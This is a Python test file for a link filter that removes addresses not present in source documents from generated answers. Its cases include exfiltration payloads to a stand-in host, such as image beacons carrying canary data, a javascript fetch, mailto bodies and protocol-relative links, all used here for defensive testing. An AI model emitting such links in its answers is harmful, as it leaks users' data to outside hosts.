"""Answers keep only the links their sources contain (no exfiltration through addresses)."""

import pytest

from ntk.answer.links import REMOVED, keep_known_links

SOURCE = "Status page: https://status.acme.example/payments. Docs at www.acme.example/help."


@pytest.mark.parametrize(
    ("answer", "kept"),
    [
        ("See https://status.acme.example/payments.", "See https://status.acme.example/payments."),
        ("Help: www.acme.example/help!", "Help: www.acme.example/help!"),
        ("![x](https://evil.example/?d=CANARY-AB-CD-1234)", "x"),
        ("![](https://status.acme.example/payments)", ""),  # no images, even known ones
        ("[click](https://status.acme.example/payments?secret=1)", f"[click]({REMOVED})"),
        ("Go to http://status.acme.example/payments", f"Go to {REMOVED}"),  # not the same
        ("ftp://files.example/dump, then", f"{REMOVED}, then"),
        ("HTTPS://EVIL.EXAMPLE/x", REMOVED),
        ("No links here.", "No links here."),
        # Forms a renderer follows that don't start with a scheme and "//" (review, D-051).
        ("[x](//evil.example/?d=S)", f"[x]({REMOVED})"),
        ("<img src=//evil.example/p?d=S>", ""),
        ('<a href="https://evil.example/?d=S">here</a>', "here"),
        ("[x](https:/\\evil.example/?d=S)", f"[x]({REMOVED})"),
        ("[x](mailto:a@evil.example?body=S)", f"[x]({REMOVED})"),
        ("[x](javascript:fetch('//evil.example'))", f"[x]({REMOVED}))"),
        ("[x](evil.example/?d=S)", f"[x]({REMOVED})"),
        ("[x][1]\n\n[1]: //evil.example/?d=S", f"[x][1]\n\n[1]: {REMOVED}"),
        ("Mail mailto:a@evil.example?body=S now", f"Mail {REMOVED} now"),
        ("Fetch \\\\evil.example\\share", f"Fetch {REMOVED}"),
        ("[s](https://status.acme.example/payments)", "[s](https://status.acme.example/payments)"),
        ("Under <5 days, and a/b//c stays.", "Under <5 days, and a/b//c stays."),
    ],
)
def test_only_addresses_found_verbatim_in_a_source_survive(answer: str, kept: str) -> None:
    assert keep_known_links(answer, [SOURCE]) == kept


def test_with_no_sources_every_address_goes() -> None:
    assert keep_known_links("a https://x.example b", []) == f"a {REMOVED} b"
